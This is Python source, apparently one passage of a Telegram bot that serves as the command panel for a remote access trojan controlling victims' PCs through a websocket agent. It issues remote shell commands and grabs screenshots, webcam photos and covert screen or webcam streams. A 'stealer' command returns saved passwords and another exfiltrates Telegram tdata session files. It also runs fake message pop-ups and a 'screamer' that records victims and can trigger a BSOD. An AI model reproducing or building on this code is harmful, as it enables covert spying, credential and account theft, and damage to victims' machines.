import asyncio
import logging
import os
import json
import uuid
import html
import base64
from datetime import datetime
from aiogram import Bot, Dispatcher, F
from aiogram.types import Message, CallbackQuery, BufferedInputFile, InlineKeyboardButton, InlineKeyboardMarkup
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.exceptions import TelegramBadRequest
from aiogram.utils.keyboard import InlineKeyboardBuilder

from config import BOT_TOKEN, FIRST_ADMIN_ID
import database as db
from keyboards import *
from ws_server import ws_server
from updater import update_manager, version_manager, auto_compiler, github_manager
from updater import VersionManager, UpdateManager, GitHubManager

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

bot = Bot(token=BOT_TOKEN)
storage = MemoryStorage()
dp = Dispatcher(storage=storage)

active_streams = {}
active_recordings = {}

screamer_settings = {}

import secrets

class InputStates(StatesGroup):
    waiting_for_message = State()
    waiting_for_cmd = State()
    waiting_for_url = State()
    waiting_for_clipboard = State()
    waiting_for_path = State()
    waiting_for_filename = State()
    waiting_for_download = State()
    waiting_for_mkdir = State()
    waiting_for_delete = State()
    waiting_for_move = State()
    waiting_for_encrypt = State()
    waiting_for_decrypt = State()
    waiting_for_key = State()
    waiting_for_rename = State()
    waiting_for_process = State()
    waiting_for_record_time = State()
    waiting_for_wallpaper = State()
    waiting_for_admin_id = State()
    waiting_for_remove_admin = State()
    waiting_for_download_folder = State()
    waiting_for_upload = State()
    waiting_for_stream_key = State()
    waiting_for_fake_telegram = State()
    waiting_for_fake_notification = State()
    waiting_for_screamer_image = State()
    waiting_for_screamer_sound = State()
    waiting_for_dashboard_username = State()
    waiting_for_dashboard_password = State()

def get_screamer_config(pc_id: str) -> dict:
    if pc_id not in screamer_settings:
        screamer_settings[pc_id] = {
            "volume": 100, "duration": 5, "record": "none", "after": "none",
            "image": None, "sound": None
        }
    return screamer_settings[pc_id]

async def check_admin(user_id: int) -> bool:
    if FIRST_ADMIN_ID and user_id == FIRST_ADMIN_ID:
        return True
    return await db.is_admin(user_id)

def format_pc_info(pc: dict) -> str:
    status = "🟢 Онлайн" if ws_server.is_online(pc['pc_id']) else "🔴 Оффлайн"
    name = pc.get('name', pc.get('ip_address', 'Unknown'))
    ip = pc.get('ip_address', 'Unknown')
    os_info = pc.get('os_info', 'N/A')
    cpu_info = pc.get('cpu_info', 'N/A')
    gpu_info = pc.get('gpu_info', 'N/A')
    ram_total = pc.get('ram_total', 'N/A')
    
    text = f"🖥 <b>{name}</b>\n\n"
    text += f"📊 Статус: {status}\n"
    text += f"🌐 IP: <code>{ip}</code>\n"
    text += f"💻 ОС: {os_info}\n"
    text += f"🔧 CPU: {cpu_info}\n"
    text += f"🎮 GPU: {gpu_info}\n"
    text += f"💾 RAM: {ram_total}\n"
    
    if pc.get('last_online'):
        text += f"🕐 Последний онлайн: {pc['last_online']}\n"
    
    return text

@dp.message(Command("start"))
async def cmd_start(message: Message):
    user_id = message.from_user.id
    await db.log_user(user_id, message.from_user.username,
                      message.from_user.first_name, message.from_user.last_name)

    if not await check_admin(user_id):
        await message.answer("⛔ Доступ запрещен. Только для администраторов.")
        return
    await show_pc_list(message)

@dp.message(Command("admin"))
async def cmd_admin(message: Message):
    if not await check_admin(message.from_user.id):
        return
    await message.answer("🔧 <b>Админ панель</b>", reply_markup=get_admin_keyboard(), parse_mode="HTML")

@dp.message(Command("myid"))
async def cmd_myid(message: Message):
    await message.answer(f"Ваш Telegram ID: <code>{message.from_user.id}</code>", parse_mode="HTML")

@dp.message(Command("stop"))
async def cmd_stop(message: Message):
    chat_id = message.chat.id
    stopped = []

    if chat_id in active_streams:
        stream_info = active_streams[chat_id]
        pc_id = stream_info.get('pc_id')
        if pc_id and ws_server.is_online(pc_id):
            await ws_server.send_command(pc_id, "stop_all")
        del active_streams[chat_id]
        stopped.append("стрим")

    if chat_id in active_recordings:
        pc_id = active_recordings[chat_id]
        if ws_server.is_online(pc_id):
            await ws_server.send_command(pc_id, "stop_all")
        del active_recordings[chat_id]
        stopped.append("запись")

    if stopped:
        await message.answer(f"🛑 Остановлено: {', '.join(stopped)}")
    else:
        await message.answer("ℹ️ Нет активных стримов или записей")

async def show_pc_list(message: Message):
    pcs = await db.get_all_pcs()
    pcs_list = []
    for pc in pcs:
        pc_dict = dict(pc)
        pc_dict['is_online'] = ws_server.is_online(pc['pc_id'])
        pcs_list.append(pc_dict)

    if not pcs_list:
        await message.answer(
            "📭 Нет подключенных ПК.\n\nЗапустите агент на ПК для подключения.",
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(text="🔄 Обновить", callback_data="refresh_pcs")]
            ])
        )
        return

    await message.answer("🖥 <b>Выберите ПК:</b>", reply_markup=get_pc_list_keyboard(pcs_list), parse_mode="HTML")

@dp.callback_query(F.data == "refresh_pcs")
async def refresh_pcs(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return

    pcs = await db.get_all_pcs()
    pcs_list = []
    for pc in pcs:
        pc_dict = dict(pc)
        pc_dict['is_online'] = ws_server.is_online(pc['pc_id'])
        pcs_list.append(pc_dict)

    try:
        if not pcs_list:
            await callback.message.edit_text(
                "📭 Нет подключенных ПК.\n\nЗапустите агент на ПК для подключения.",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🔄 Обновить", callback_data="refresh_pcs")]
                ])
            )
        else:
            await callback.message.edit_text(
                "🖥 <b>Выберите ПК:</b>",
                reply_markup=get_pc_list_keyboard(pcs_list),
                parse_mode="HTML"
            )
        await callback.answer("✅ Обновлено")
    except TelegramBadRequest:
        await callback.answer("✅ Без изменений")

@dp.callback_query(F.data == "back_to_pcs")
async def back_to_pcs(callback: CallbackQuery):
    pcs = await db.get_all_pcs()
    pcs_list = []
    for pc in pcs:
        pc_dict = dict(pc)
        pc_dict['is_online'] = ws_server.is_online(pc['pc_id'])
        pcs_list.append(pc_dict)

    try:
        if not pcs_list:
            await callback.message.edit_text(
                "📭 Нет подключенных ПК.",
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🔄 Обновить", callback_data="refresh_pcs")]
                ])
            )
        else:
            await callback.message.edit_text(
                "🖥 <b>Выберите ПК:</b>",
                reply_markup=get_pc_list_keyboard(pcs_list),
                parse_mode="HTML"
            )
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("pc:"))
async def select_pc(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return

    pc_id = callback.data.split(":")[1]
    pc = await db.get_pc(pc_id)

    if not pc:
        await callback.answer("❌ ПК не найден", show_alert=True)
        return

    pc_dict = dict(pc)
    pc_dict['is_online'] = ws_server.is_online(pc_id)

    try:
        await callback.message.edit_text(
            format_pc_info(pc_dict),
            reply_markup=get_pc_menu_keyboard(pc_id),
            parse_mode="HTML"
        )
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("power:"))
async def power_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("⚡ <b>Управление питанием</b>",
                                         reply_markup=get_power_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("fun:"))
async def fun_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("🎭 <b>Приколы</b>",
                                         reply_markup=get_fun_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("screamer_menu:"))
async def screamer_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    await screamer_menu_direct(callback, pc_id)

async def screamer_menu_direct(callback: CallbackQuery, pc_id: str):
    settings = get_screamer_config(pc_id)

    has_image = "✅" if settings.get("image") else "❌"
    has_sound = "✅" if settings.get("sound") else "❌"

    record_map = {'none': 'Нет', 'webcam_audio': 'Камера+Звук', 'webcam': 'Камера', 'audio': 'Звук'}
    after_map = {'none': 'Нет', 'bsod': 'BSOD', 'restart': 'Перезагрузка', 'shutdown': 'Выключение'}

    text = f"😱 <b>СКРИМЕР</b>\n\n"
    text += f"🔊 Громкость: {settings['volume']}%\n"
    text += f"⏱ Длительность: {settings['duration']}с\n"
    text += f"📹 Запись: {record_map.get(settings['record'], 'Нет')}\n"
    text += f"⚡ После: {after_map.get(settings['after'], 'Нет')}\n"
    text += f"🖼 Картинка: {has_image}\n"
    text += f"🔊 Звук: {has_sound}"

    try:
        await callback.message.edit_text(text, reply_markup=get_screamer_menu_keyboard(pc_id, settings), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("scr_vol:"))
async def screamer_volume_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("🔊 <b>Выберите громкость скримера:</b>",
                                         reply_markup=get_screamer_volume_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("scr_set_vol:"))
async def set_screamer_volume(callback: CallbackQuery):
    parts = callback.data.split(":")
    volume = int(parts[1])
    pc_id = parts[2]

    settings = get_screamer_config(pc_id)
    settings["volume"] = volume

    await callback.answer(f"✅ Громкость: {volume}%")
    await screamer_menu(callback)

@dp.callback_query(F.data.startswith("scr_dur:"))
async def screamer_duration_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("⏱ <b>Выберите длительность скримера:</b>",
                                         reply_markup=get_screamer_duration_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("scr_set_dur:"))
async def set_screamer_duration(callback: CallbackQuery):
    parts = callback.data.split(":")
    duration = int(parts[1])
    pc_id = parts[2]

    settings = get_screamer_config(pc_id)
    settings["duration"] = duration

    await callback.answer(f"✅ Длительность: {duration}с")
    await screamer_menu_direct(callback, pc_id)

@dp.callback_query(F.data.startswith("scr_rec:"))
async def screamer_record_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("📹 <b>Что записывать во время скримера:</b>",
                                         reply_markup=get_screamer_record_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("scr_set_rec:"))
async def set_screamer_record(callback: CallbackQuery):
    parts = callback.data.split(":")
    record = parts[1]
    pc_id = parts[2]

    settings = get_screamer_config(pc_id)
    settings["record"] = record

    rec_text = {"none": "Нет", "webcam_audio": "Камера+Звук", "webcam": "Камера", "audio": "Звук"}.get(record)
    await callback.answer(f"✅ Запись: {rec_text}")
    await screamer_menu_direct(callback, pc_id)

@dp.callback_query(F.data.startswith("scr_after:"))
async def screamer_after_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("⚡ <b>Действие после скримера:</b>",
                                         reply_markup=get_screamer_after_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("scr_set_after:"))
async def set_screamer_after(callback: CallbackQuery):
    parts = callback.data.split(":")
    after = parts[1]
    pc_id = parts[2]

    settings = get_screamer_config(pc_id)
    settings["after"] = after

    after_text = {"none": "Нет", "bsod": "BSOD", "restart": "Перезагрузка", "shutdown": "Выключение"}.get(after)
    await callback.answer(f"✅ После: {after_text}")
    await screamer_menu_direct(callback, pc_id)

@dp.callback_query(F.data.startswith("scr_image:"))
async def screamer_image_request(callback: CallbackQuery, state: FSMContext):
    pc_id = callback.data.split(":")[1]
    await state.update_data(pc_id=pc_id)
    await state.set_state(InputStates.waiting_for_screamer_image)
    await callback.message.answer("🖼 <b>Отправьте изображение для скримера:</b>\n\n"
                                  "Рекомендуемый размер: 1920x1080", parse_mode="HTML")
    await callback.answer()

@dp.message(InputStates.waiting_for_screamer_image, F.photo)
async def handle_screamer_image(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")

    photo = message.photo[-1]
    file = await bot.get_file(photo.file_id)
    file_data = await bot.download_file(file.file_path)

    settings = get_screamer_config(pc_id)
    settings["image"] = base64.b64encode(file_data.read()).decode()

    await message.answer("✅ Изображение загружено!", reply_markup=get_screamer_menu_keyboard(pc_id, settings))
    await state.clear()

@dp.callback_query(F.data.startswith("scr_sound:"))
async def screamer_sound_request(callback: CallbackQuery, state: FSMContext):
    pc_id = callback.data.split(":")[1]
    await state.update_data(pc_id=pc_id)
    await state.set_state(InputStates.waiting_for_screamer_sound)
    await callback.message.answer("🔊 <b>Отправьте аудио/голосовое для скримера:</b>\n\n"
                                  "Поддерживаются: MP3, WAV, OGG", parse_mode="HTML")
    await callback.answer()

@dp.message(InputStates.waiting_for_screamer_sound, F.audio | F.voice | F.document)
async def handle_screamer_sound(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")

    if message.audio:
        file = await bot.get_file(message.audio.file_id)
    elif message.voice:
        file = await bot.get_file(message.voice.file_id)
    elif message.document:
        file = await bot.get_file(message.document.file_id)
    else:
        await message.answer("❌ Отправьте аудио файл")
        return

    file_data = await bot.download_file(file.file_path)

    settings = get_screamer_config(pc_id)
    settings["sound"] = base64.b64encode(file_data.read()).decode()

    await message.answer("✅ Звук загружен!", reply_markup=get_screamer_menu_keyboard(pc_id, settings))
    await state.clear()

@dp.callback_query(F.data.startswith("scr_run:"))
async def run_screamer(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return

    pc_id = callback.data.split(":")[1]

    if not ws_server.is_online(pc_id):
        await callback.answer("❌ ПК оффлайн", show_alert=True)
        return

    settings = get_screamer_config(pc_id)

    has_image = bool(settings.get("image"))
    has_sound = bool(settings.get("sound"))

    if not has_image and not has_sound:
        await callback.answer("❌ Добавьте фото или звук!", show_alert=True)
        return

    await callback.answer("😱 Запуск скримера...")

    result = await ws_server.send_command(pc_id, "screamer", {
        "volume": settings["volume"],
        "duration": settings["duration"],
        "record": settings["record"],
        "after": settings["after"],
        "image": settings.get("image"),
        "sound": settings.get("sound")
    }, timeout=settings["duration"] + 60)

    if result.get("error"):
        await callback.message.answer(f"❌ Ошибка: {result['error']}")
        return

    if result.get("recording"):
        try:
            rec_data = base64.b64decode(result["recording"])
            filename = result.get("filename", "recording.mp4")
            file = BufferedInputFile(rec_data, filename=filename)

            if filename.endswith('.wav') or filename.endswith('.mp3'):
                await callback.message.answer_audio(file, caption="🎤 Запись звука реакции на скример")
            else:
                await callback.message.answer_video(file, caption="📹 Запись реакции на скример")
        except Exception as e:
            await callback.message.answer(f"⚠️ Скример выполнен, но запись не удалось отправить: {e}")
    else:
        await callback.message.answer("✅ Скример выполнен!")

    await db.add_log(callback.from_user.id, pc_id, "screamer")

@dp.callback_query(F.data.startswith("sound:"))
async def sound_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("🔊 <b>Управление звуком</b>",
                                         reply_markup=get_sound_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("security:"))
async def security_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("🛡 <b>Безопасность</b>",
                                         reply_markup=get_security_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("network:"))
async def network_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("🌐 <b>Сеть</b>",
                                         reply_markup=get_network_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("clipboard:"))
async def clipboard_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("📋 <b>Буфер обмена</b>",
                                         reply_markup=get_clipboard_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("media:"))
async def media_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("🎬 <b>Мультимедиа</b>",
                                         reply_markup=get_media_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("files:"))
async def files_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("📁 <b>Управление файлами</b>",
                                         reply_markup=get_files_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("encrypt_menu:"))
async def encrypt_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("🔐 <b>Шифрование</b>",
                                         reply_markup=get_encrypt_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("quality_menu:"))
async def quality_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("⚙️ <b>Настройки качества</b>\n\nВыберите что настроить:",
                                         reply_markup=get_quality_menu_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("quality_stream:"))
async def quality_stream_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("📊 <b>Качество стрима</b>\n\nВыберите пресет:",
                                         reply_markup=get_stream_quality_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("quality_record:"))
async def quality_record_menu(callback: CallbackQuery):
    pc_id = callback.data.split(":")[1]
    try:
        await callback.message.edit_text("🎬 <b>Качество записи</b>\n\nВыберите пресет:",
                                         reply_markup=get_record_quality_keyboard(pc_id), parse_mode="HTML")
    except TelegramBadRequest:
        pass
    await callback.answer()

@dp.callback_query(F.data.startswith("set_stream_q:"))
async def set_stream_quality(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return

    parts = callback.data.split(":")
    quality = parts[1]
    pc_id = parts[2]

    if not ws_server.is_online(pc_id):
        await callback.answer("❌ ПК оффлайн", show_alert=True)
        return

    result = await ws_server.send_command(pc_id, "set_stream_quality", {"quality": quality})

    if result.get("error"):
        await callback.answer(f"❌ {result['error']}", show_alert=True)
    else:
        await callback.answer(f"✅ {result.get('status', 'OK')}")
        try:
            text = f"✅ <b>Качество стрима установлено:</b>\n\n"
            text += f"📊 Пресет: <code>{quality}</code>\n"
            text += f"🖥 Разрешение: {result.get('resolution', '?')}\n"
            text += f"🎬 FPS: {result.get('fps', '?')}\n"
            text += f"📡 Битрейт: {result.get('bitrate', '?')}"
            await callback.message.edit_text(text, reply_markup=get_quality_menu_keyboard(pc_id), parse_mode="HTML")
        except TelegramBadRequest:
            pass

@dp.callback_query(F.data.startswith("set_record_q:"))
async def set_record_quality(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return

    parts = callback.data.split(":")
    quality = parts[1]
    pc_id = parts[2]

    if not ws_server.is_online(pc_id):
        await callback.answer("❌ ПК оффлайн", show_alert=True)
        return

    result = await ws_server.send_command(pc_id, "set_record_quality", {"quality": quality})

    if result.get("error"):
        await callback.answer(f"❌ {result['error']}", show_alert=True)
    else:
        await callback.answer(f"✅ {result.get('status', 'OK')}")
        try:
            text = f"✅ <b>Качество записи установлено:</b>\n\n"
            text += f"📊 Пресет: <code>{quality}</code>\n"
            text += f"🖥 Разрешение: {result.get('resolution', '?')}\n"
            text += f"🎬 FPS: {result.get('fps', '?')}"
            await callback.message.edit_text(text, reply_markup=get_quality_menu_keyboard(pc_id), parse_mode="HTML")
        except TelegramBadRequest:
            pass

@dp.callback_query(F.data.startswith("stream_menu:"))
async def show_stream_platform_menu(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return

    parts = callback.data.split(":")
    stream_type = parts[1]
    pc_id = parts[2]

    if not ws_server.is_online(pc_id):
        await callback.answer("❌ ПК оффлайн", show_alert=True)
        return

    stream_name = "экрана" if stream_type == "screen" else "камеры"

    await callback.message.edit_text(
        f"📡 <b>Стрим {stream_name}</b>\n\nВыберите платформу:",
        parse_mode="HTML",
        reply_markup=get_stream_platform_keyboard(pc_id, stream_type)
    )
    await callback.answer()

@dp.callback_query(F.data.startswith("stream:"))
async def request_stream_key(callback: CallbackQuery, state: FSMContext):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return

    parts = callback.data.split(":")
    platform = parts[1]
    stream_type = parts[2]
    pc_id = parts[3]

    if not ws_server.is_online(pc_id):
        await callback.answer("❌ ПК оффлайн", show_alert=True)
        return

    await state.update_data(pc_id=pc_id, stream_type=stream_type, platform=platform)
    await state.set_state(InputStates.waiting_for_stream_key)

    stream_name = "экрана" if stream_type == "screen" else "камеры"

    if platform == "twitch":
        text = f"""🟣 <b>Стрим {stream_name} на Twitch</b>

<b>Инструкция:</b>
1. Откройте <a href="https://dashboard.twitch.tv/settings/stream">Twitch Dashboard</a>
2. Скопируйте <b>Primary Stream Key</b>
3. Отправьте его сюда

⚠️ <b>Требуется FFmpeg на ПК!</b>"""
    else:  # youtube
        text = f"""🔴 <b>Стрим {stream_name} на YouTube</b>

<b>Инструкция:</b>
1. Откройте <a href="https://studio.youtube.com">YouTube Studio</a>
2. Нажмите "Создать" → "Начать трансляцию"
3. Скопируйте <b>Ключ трансляции</b> (Stream Key)
4. Отправьте его сюда

⚠️ <b>Требуется FFmpeg на ПК!</b>"""

    await callback.message.answer(text, parse_mode="HTML", disable_web_page_preview=True)
    await callback.answer()

@dp.message(InputStates.waiting_for_stream_key)
async def start_stream(message: Message, state: FSMContext):
    data = await state.get_data()
    pc_id = data.get("pc_id")
    stream_type = data.get("stream_type")
    platform = data.get("platform", "twitch")
    stream_key = message.text.strip()
    chat_id = message.chat.id

    try:
        await message.delete()
    except:
        pass

    await state.clear()

    if not stream_key:
        await message.answer("❌ Ключ не может быть пустым")
        return

    if chat_id in active_streams:
        old_pc = active_streams[chat_id].get('pc_id')
        if old_pc and ws_server.is_online(old_pc):
            await ws_server.send_command(old_pc, "stop_all")

    platform_name = "Twitch" if platform == "twitch" else "YouTube"
    status_msg = await message.answer(f"⏳ Запуск стрима на {platform_name}...")

    result = await ws_server.send_command(
        pc_id,
        f"start_{stream_type}_stream",
        {"stream_key": stream_key, "platform": platform},
        timeout=20
    )

    if result.get("error"):
        await status_msg.edit_text(f"❌ Ошибка: {result['error']}")
        return

    stream_name = "экрана" if stream_type == "screen" else "камеры"

    if platform == "twitch":
        text = f"""🟣 <b>Стрим {stream_name} запущен на Twitch!</b>

🎬 Трансляция появится через 10-30 секунд
🔗 <a href="https://twitch.tv">Twitch Dashboard</a>

ℹ️ {result.get('info', '')}"""
    else:  # youtube
        text = f"""🔴 <b>Стрим {stream_name} запущен на YouTube!</b>

🎬 Трансляция появится через 10-30 секунд
🔗 <a href="https://studio.youtube.com">YouTube Studio</a>

ℹ️ {result.get('info', '')}"""

    await status_msg.edit_text(text, parse_mode="HTML",
                               reply_markup=get_stream_keyboard(pc_id),
                               disable_web_page_preview=True)

    active_streams[chat_id] = {'pc_id': pc_id, 'stream_type': stream_type, 'platform': platform}
    await db.add_log(message.from_user.id, pc_id, f"{platform}_stream_{stream_type}")

@dp.callback_query(F.data.startswith("cmd:"))
async def execute_command(callback: CallbackQuery):
    if not await check_admin(callback.from_user.id):
        await callback.answer("⛔ Доступ запрещен", show_alert=True)
        return

    parts = callback.data.split(":")
    command = parts[1]
    pc_id = parts[2]
    chat_id = callback.message.chat.id

    if command == "stop_all":
        if chat_id in active_streams:
            stream_pc = active_streams[chat_id].get('pc_id')
            if stream_pc and ws_server.is_online(stream_pc):
                await ws_server.send_command(stream_pc, "stop_all")
            if stream_pc:
                await ws_server.stop_stream(stream_pc, None)
            del active_streams[chat_id]

        if chat_id in active_recordings:
            rec_pc = active_recordings[chat_id]
            if ws_server.is_online(rec_pc):
                await ws_server.send_command(rec_pc, "stop_all")
            del active_recordings[chat_id]

        await callback.answer("🛑 Всё остановлено")
        await callback.message.answer("🛑 Все стримы и записи остановлены",
                                       reply_markup=get_back_keyboard(pc_id, "media"))
        return

    if not ws_server.is_online(pc_id):
        await callback.answer("❌ ПК оффлайн", show_alert=True)
        return

    await callback.answer("⏳ Выполняется...")
    await db.add_log(callback.from_user.id, pc_id, command)

    result = await ws_server.send_command(pc_id, command)

    if result.get("error"):
        await callback.message.answer(f"❌ Ошибка: {result['error']}")
        return

    if command == "screenshot" or command == "webcam_photo":
        if result.get("data"):
            image_data = base64.b64decode(result["data"])
            photo = BufferedInputFile(image_data, filename="photo.png" if command == "screenshot" else "photo.jpg")
            await callback.message.answer_photo(photo, reply_markup=get_back_keyboard(pc_id, "media"))
        else:
            await callback.message.answer(f"❌ Ошибка: {result.get('error', 'Не удалось получить изображение')}")

    elif command == "processes":
        processes = result.get("processes", "Нет данных")
        await callback.message.answer(f"📊 <b>Процессы:</b>\n<pre>{processes[:4000]}</pre>",
                                       parse_mode="HTML", reply_markup=get_back_keyboard(pc_id, "security"))

    elif command == "full_report":
        report = result.get("report", "Нет данных")
        report = html.escape(report)
        await callback.message.answer(f"📋 <b>Полный отчёт:</b>\n<pre>{report[:4000]}</pre>",
                                       parse_mode="HTML", reply_markup=get_back_keyboard(pc_id, "security"))

    elif command == "clipboard_get":
        text = result.get("text", "Буфер пуст")
        text = html.escape(text)
        await callback.message.answer(f"📋 <b>Буфер обмена:</b>\n<pre>{text[:4000]}</pre>",
                                       parse_mode="HTML", reply_markup=get_back_keyboard(pc_id, "clipboard"))

    elif command == "list_dir":
        files = result.get("files", "Нет данных")
        path = result.get("path", "")
        files = html.escape(files)
        path = html.escape(path)
        await callback.message.answer(f"📂 <b>Содержимое:</b> <code>{path}</code>\n<pre>{files[:4000]}</pre>",
                                       parse_mode="HTML", reply_markup=get_back_keyboard(pc_id, "files"))

    elif command == "stealer":
        data = result.get("data", "")
        if data:
            file = BufferedInputFile(data.encode(), filename="passwords.txt")
            await callback.message.answer_document(file, reply_markup=get_back_keyboard(pc_id, "security"))
        else:
            await callback.message.answer("❌ Данные не найдены")

    elif command == "steal_telegram":
        if result.get("error"):
            await callback.message.answer(f"❌ {result['error']}")
        elif result.get("data"):
            tdata_bytes = base64.b64decode(result["data"])
            files_list = result.get("files", [])
            size = result.get("size", len(tdata_bytes))

            file = BufferedInputFile(tdata_bytes, filename="tdata.zip")
            caption = f"📱 <b>Telegram tdata</b>\n\n📁 Файлы: {', '.join(files_list)}\n💾 Размер: {size} байт\n\n⚠️ Распакуйте в папку Telegram Desktop"
            await callback.message.answer_document(file, caption=caption, parse_mode="HTML",
                                                   reply_markup=get_back_keyboard(pc_id, "security"))
        else:
            await callback.message.answer("❌ tdata не найдена")

    elif command == "get_quality":
        stream_q = result.get("stream", "?")
        record_q = result.get("record", "?")
        text = f"⚙️ <b>Текущие настройки качества:</b>\n\n"
        text += f"📊 <b>Стрим:</b> {stream_q}\n"
        text += f"🎬 <b>Запись:</b> {record_q}"
        await callback.message.answer(text, parse_mode="HTML", reply_markup=get_quality_menu_keyboard(pc_id))

    else:
        status = result.get("status", "Выполнено")
        await callback.message.answer(f"✅ {status}")

@dp.callback_query(F.data.startswith("input:"))
async def request_input(callback: CallbackQuery, state: FSMContext):
    parts = callback.data.split(":")
    input_type = parts[1]
    pc_id = parts[2]

    await state.update_data(pc_id=pc_id, input_type=input_type)

    prompts = {
        "message": "💬 Введите сообщение для отображения:",
        "cmd": "💻 Введите CMD команду:",
        "open_url": "🌐 Введите URL для открытия:",
        "clipboard_set": "📋 Введите текст для буфера обмена:",
        "cd": "📁 Введите путь для перехода:",
        "download": "📥 Введите путь к файлу для скачивания:",
        "mkdir": "📁 Введите имя папки:",
        "delete": "🗑 Введите путь для удаления:",
        "move": "📂 Введите: исходный_путь -> целевой_путь",
        "encrypt": "🔐 Введите путь к файлу/папке для шифрования:",
        "decrypt": "🔓 Введите путь к файлу/папке для расшифровки:",
        "change_key": "🔑 Введите новый ключ шифрования:",
        "kill_process": "❌ Введите имя или PID процесса:",
        "record_audio": "🎤 Введите длительность записи (секунды):",
        "record_screen": "🎬 Введите длительность записи экрана (секунды):",
        "record_webcam": "📹 Введите длительность записи камеры (секунды):",
        "wallpaper": "🖼 Отправьте изображение или URL для обоев:",
        "download_folder": "📦 Введите путь к папке для скачивания:",
        "fake_telegram": "📱 Фейк Telegram. Введите:\nИмя отправителя\nТекст сообщения\nЦвет аватарки (необязательно, например #ff5555)",
        "fake_notification": "🔔 Фейк уведомление. Введите:\nНазвание приложения\nЗаголовок\nТекст\nЦвет иконки (необязательно)",
    }

    states_map = {
        "message": InputStates.waiting_for_message,
        "cmd": InputStates.waiting_for_cmd,
        "open_url": InputStates.waiting_for_url,
        "clipboard_set": InputStates.waiting_for_clipboard,
        "cd": InputStates.waiting_for_path,
        "download": InputStates.waiting_for_download,
        "mkdir": InputStates.waiting_for_mkdir,
        "delete": InputStates.waiting_for_delete,
        "move": InputStates.waiting_for_move,
